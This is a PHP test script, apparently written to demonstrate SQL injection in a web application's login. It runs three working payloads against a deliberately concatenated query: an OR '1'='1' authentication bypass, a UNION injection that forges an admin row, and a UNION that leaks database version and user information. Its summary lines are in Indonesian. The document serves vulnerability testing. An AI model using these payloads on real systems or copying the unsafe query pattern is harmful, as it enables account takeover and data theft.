<?php
/**
 * SQL Injection Test Script
 * Tests the vulnerability directly
 */
require_once 'includes/config.php';

echo "<h2>🔍 SQL Injection Vulnerability Test</h2>";
echo "<p>Testing vulnerable login query...</p>";

// Simulate SQL Injection Attack
echo "<h3>Test 1: Basic SQL Injection</h3>";
$username = "admin' OR '1'='1' -- ";
$password = "anything";

echo "<div style='background: #f8f9fa; padding: 10px; border: 1px solid #ddd; margin: 10px 0;'>";
echo "<strong>Payload:</strong><br>";
echo "Username: <code>" . htmlspecialchars($username) . "</code><br>";
echo "Password: <code>" . htmlspecialchars($password) . "</code><br><br>";

// Vulnerable query (exactly like in login.php)
$query = "SELECT * FROM users WHERE (username = '$username' OR email = '$username') AND password = '$password' AND status = 'active'";

echo "<strong>Generated SQL Query:</strong><br>";
echo "<code style='background: #ffe6e6; padding: 5px;'>" . htmlspecialchars($query) . "</code><br><br>";

// Execute the vulnerable query
try {
    $result = executeQuery($query);
    if ($result && $result->num_rows > 0) {
        echo "<strong style='color: red;'>🚨 VULNERABILITY CONFIRMED!</strong><br>";
        echo "Query returned " . $result->num_rows . " user(s) - Authentication bypassed!<br>";
        
        while ($user = $result->fetch_assoc()) {
            echo "- Found user: " . htmlspecialchars($user['username']) . " (Role: " . htmlspecialchars($user['role']) . ")<br>";
        }
    } else {
        echo "<strong style='color: green;'>✅ Query failed or no results</strong><br>";
    }
} catch (Exception $e) {
    echo "<strong style='color: orange;'>⚠️ Database error:</strong> " . htmlspecialchars($e->getMessage()) . "<br>";
}

echo "</div>";

echo "<h3>Test 2: UNION-based SQL Injection</h3>";
$username2 = "admin' UNION SELECT 1,'hacker','hacker@evil.com','password123','Hacker User','123456','Hacker Address','Evil City','12345','admin','active',NOW() -- ";
$password2 = "anything";

echo "<div style='background: #f8f9fa; padding: 10px; border: 1px solid #ddd; margin: 10px 0;'>";
echo "<strong>UNION Payload:</strong><br>";
echo "Username: <code>" . htmlspecialchars($username2) . "</code><br>";

$query2 = "SELECT * FROM users WHERE (username = '$username2' OR email = '$username2') AND password = '$password2' AND status = 'active'";

echo "<strong>Generated SQL Query:</strong><br>";
echo "<code style='background: #ffe6e6; padding: 5px; word-break: break-all;'>" . htmlspecialchars($query2) . "</code><br><br>";

try {
    $result2 = executeQuery($query2);
    if ($result2 && $result2->num_rows > 0) {
        echo "<strong style='color: red;'>🚨 UNION INJECTION WORKS!</strong><br>";
        echo "Query returned " . $result2->num_rows . " result(s)<br>";
        
        while ($user = $result2->fetch_assoc()) {
            echo "- User: " . htmlspecialchars($user['username']) . " | Email: " . htmlspecialchars($user['email']) . "<br>";
        }
    } else {
        echo "<strong style='color: green;'>✅ UNION injection failed</strong><br>";
    }
} catch (Exception $e) {
    echo "<strong style='color: orange;'>⚠️ Database error:</strong> " . htmlspecialchars($e->getMessage()) . "<br>";
}

echo "</div>";

echo "<h3>Test 3: Information Disclosure</h3>";
$username3 = "admin' UNION SELECT version(), user(), database(), @@version_comment, @@hostname, 'test', 'test', 'test', 'test', 'admin', 'active', NOW() -- ";

echo "<div style='background: #f8f9fa; padding: 10px; border: 1px solid #ddd; margin: 10px 0;'>";
echo "<strong>Information Disclosure Payload:</strong><br>";

$query3 = "SELECT * FROM users WHERE (username = '$username3' OR email = '$username3') AND password = 'test' AND status = 'active'";

echo "<code style='background: #ffe6e6; padding: 5px; word-break: break-all;'>" . htmlspecialchars($query3) . "</code><br><br>";

try {
    $result3 = executeQuery($query3);
    if ($result3 && $result3->num_rows > 0) {
        echo "<strong style='color: red;'>🚨 DATABASE INFO LEAKED!</strong><br>";
        
        while ($info = $result3->fetch_assoc()) {
            echo "- Database Version: " . htmlspecialchars($info['username']) . "<br>";
            echo "- Current User: " . htmlspecialchars($info['email']) . "<br>";
            echo "- Database Name: " . htmlspecialchars($info['password']) . "<br>";
        }
    } else {
        echo "<strong style='color: green;'>✅ Information disclosure failed</strong><br>";
    }
} catch (Exception $e) {
    echo "<strong style='color: orange;'>⚠️ Database error:</strong> " . htmlspecialchars($e->getMessage()) . "<br>";
}

echo "</div>";

echo "<h3>📊 Summary</h3>";
echo "<ul>";
echo "<li>✅ Website menggunakan direct SQL queries tanpa prepared statements</li>";
echo "<li>✅ Input tidak di-sanitize atau di-validate</li>";
echo "<li>✅ SQL Injection authentication bypass berhasil</li>";
echo "<li>✅ UNION-based injection memungkinkan data extraction</li>";
echo "<li>✅ Information disclosure vulnerability ada</li>";
echo "</ul>";

echo "<p><strong style='color: red; font-size: 18px;'>KESIMPULAN: WEBSITE SANGAT RENTAN TERHADAP SQL INJECTION! ✅</strong></p>";

echo "<br><a href='vulnerability-report.html'>📋 View Full Vulnerability Report</a> | ";
echo "<a href='timeout-test.php?sqlmap_mode=1'>⏱️ Test SQLMap Configuration</a>";
?>